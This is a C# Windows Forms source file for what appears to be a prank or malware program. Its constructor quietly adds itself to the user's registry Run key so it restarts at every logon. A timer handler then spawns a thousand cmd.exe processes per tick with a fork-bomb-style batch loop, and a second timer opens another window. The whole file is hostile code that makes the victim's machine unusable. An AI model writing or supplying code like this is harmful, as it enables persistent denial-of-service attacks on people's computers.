using System.Diagnostics;
using System.Windows.Forms;
using System;
using System.Runtime.InteropServices;
using System.Drawing;


namespace berukurtkuza300kmnepoh
{
    public partial class Form1 : Form
    {
        public int n { get; private set; }
        public int j { get; private set; }

        public Form1()
        {
            InitializeComponent();

            try
            {
                Microsoft.Win32.Registry.CurrentUser
                    .OpenSubKey(@"SOFTWARE\Microsoft\Windows\CurrentVersion\Run", true).SetValue("aHaHa", Application.ExecutablePath);
            }
            catch { }

        }

        private void timer1_Tick(object sender, EventArgs e)
        {
            n = 1000;
            
            
                for (int i = n; i > 0; i--)
                {
                    Process.Start("cmd.exe", "@echo off" +
                        ":a" +
                        "start cmd" +
                        "start cmd" +
                        "start cmd" +
                        "start cmd" +
                        "goto a");
                }
                if (timer2.Enabled == false) { timer1.Stop(); n = 1; }
            ;
            
           
        }

        private void timer2_Tick(object sender, EventArgs e)
        {
            timer1.Enabled=false;
            for (int j=1; j > 0; j--)
            {
                Form2 f2 = new Form2();
                f2.Show();
                timer2.Enabled = false;

            }
            
            


        }

        private void button1_Click(object sender, EventArgs e)
        {
            ++n;
            n++;
        }
    }
}
